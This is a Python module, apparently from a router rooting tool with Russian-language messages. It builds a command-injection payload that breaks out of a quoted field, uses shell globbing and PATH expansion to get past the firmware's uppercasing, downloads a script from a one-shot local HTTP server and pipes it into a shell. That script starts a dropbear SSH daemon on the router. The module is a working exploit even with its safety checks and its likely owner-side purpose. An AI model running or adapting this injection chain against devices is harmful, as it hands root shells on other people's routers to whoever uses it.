"""One-shot, per-target HTTP stage: no filesystem directory exposure."""
from __future__ import annotations
import http.server
import secrets
import socket
import threading
import time
from .core import SafetyError, local_ip_for, validate_target
from .router import AmbiguousActivationError

STDIN_GLOB = '/[!0-9][!0-9][!0-9][!0-9]/[!0-9][!0-9][!0-9][!0-9]/??/0'

def build_payload(att: str, path: str) -> str:
    # All significant letters in this payload must be uppercase due to firmware upper().
    if not path.startswith('/S') or not path[2:].isalnum() or path != path.upper():
        raise SafetyError('Некорректный путь служебного ресурса.')
    if not all(c in '0123456789.:' for c in att):
        raise SafetyError('Некорректный локальный HTTP-адрес.')
    return "\n".join(["x' #", 'A=${PATH#*:}', 'C=${A%%:*}',
                      f'$C/???? HTTP://{att}{path}| . {STDIN_GLOB} #'])

# Never destroy an existing nonempty host key; preserve a 0-byte stock placeholder.
# Safe only for activation when SSH port was established as CLOSED beforehand.
STAGE_SCRIPT = b'''#!/bin/sh
set -e
KEY=/etc/dropbear/dropbear_rsa_host_key
mkdir -p /etc/dropbear
if [ ! -s "$KEY" ]; then
    if [ -e "$KEY" ]; then
        if [ -e "$KEY.be6500-original-empty" ]; then exit 1; fi
        mv "$KEY" "$KEY.be6500-original-empty"
    fi
    dropbearkey -t rsa -f "$KEY"
fi
chmod 600 "$KEY"
/usr/sbin/dropbear -p 22
'''

class StageServer:
    def __init__(self, target_ip: str):
        self.target = validate_target(target_ip)
        self.bind = local_ip_for(target_ip)
        self.path = '/S' + secrets.token_hex(16).upper()
        self.downloaded = threading.Event()
        self._claim_lock = threading.Lock()
        self._claimed = False
        owner = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.client_address[0] != owner.target or self.path != owner.path:
                    self.send_error(404)
                    return
                with owner._claim_lock:
                    if owner._claimed:
                        self.send_error(410)
                        return
                    owner._claimed = True
                try:
                    self.send_response(200)
                    self.send_header('Content-Type', 'text/plain; charset=us-ascii')
                    self.send_header('Cache-Control', 'no-store')
                    self.send_header('Content-Length', str(len(STAGE_SCRIPT)))
                    self.end_headers()
                    self.wfile.write(STAGE_SCRIPT)
                    self.wfile.flush()
                    owner.downloaded.set()
                except OSError:
                    pass
            def log_message(self, format, *args):
                pass
        self.server = http.server.ThreadingHTTPServer((self.bind, 0), Handler)
        self.server.daemon_threads = True
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    def __enter__(self):
        self.thread.start()
        return self

    def __exit__(self, *args):
        self.server.shutdown()
        self.server.server_close()
        self.thread.join(timeout=2)

    @property
    def payload(self):
        return build_payload(f'{self.bind}:{self.server.server_port}', self.path)


def tcp_open(ip: str, port: int = 22, timeout: float = 2) -> bool:
    try:
        with socket.create_connection((validate_target(ip), port), timeout=timeout):
            return True
    except OSError:
        return False


def activate(web, on_progress, cancel: threading.Event) -> bool:
    """A port-opening check is not root verification; GUI must verify uid=0."""
    if cancel.is_set():
        raise SafetyError('Отменено до отправки запроса активации.')
    if tcp_open(web.ip):
        raise SafetyError('SSH уже слушает порт 22. Повторная активация запрещена.')
    on_progress('Временный локальный сервер: только одноразовый файл и адрес роутера.')
    with StageServer(web.ip) as stage:
        if cancel.is_set():
            raise SafetyError('Отменено до отправки запроса активации.')
        try:
            web.activate_request(stage.payload)
        except AmbiguousActivationError:
            # Only transport uncertainty *during* the activation request merits
            # a brief observation: a rejected preflight must stop immediately.
            on_progress('Ответ запроса неопределённый; проверяем фактическое состояние.')
        deadline = time.monotonic() + 35
        while time.monotonic() < deadline:
            if cancel.is_set():
                raise SafetyError('Отменено. Проверьте состояние SSH перед повторным запуском.')
            if tcp_open(web.ip, timeout=0.7):
                on_progress('SSH-порт 22 открылся. Требуется подтвердить вход root.')
                return True
            time.sleep(0.7)
        if stage.downloaded.is_set():
            raise SafetyError('Роутер получил служебный файл, но SSH не запустился. Автоповтор запрещён.')
        raise SafetyError('Обратного подключения и работающего SSH нет. Проверьте брандмауэр и сеть.')


def probe_ssh_banner(ip: str, timeout: float = 3.0) -> str | None:
    """Read a bounded, untrusted SSH greeting without authenticating or changing router state.

    A failed banner probe is inconclusive and must not disable later verification.
    """
    try:
        with socket.create_connection((validate_target(ip), 22), timeout=timeout) as conn:
            conn.settimeout(timeout)
            for _ in range(4):  # SSH allows a few pre-identification lines
                data = bytearray()
                while len(data) < 256:
                    c = conn.recv(1)
                    if not c:
                        return None
                    if c == b'\n':
                        break
                    data.extend(c)
                line = bytes(data).strip(b'\r').decode('ascii', 'replace')
                if line.startswith('SSH-2.0-') or line.startswith('SSH-1.99-'):
                    if all(32 <= ord(c) <= 126 for c in line) and len(line) <= 100:
                        return line
                    return 'SSH-приветствие получено'
                if line.startswith('SSH-'):
                    return 'SSH-приветствие неизвестной версии'
    except (OSError, TimeoutError):
        pass
    return None
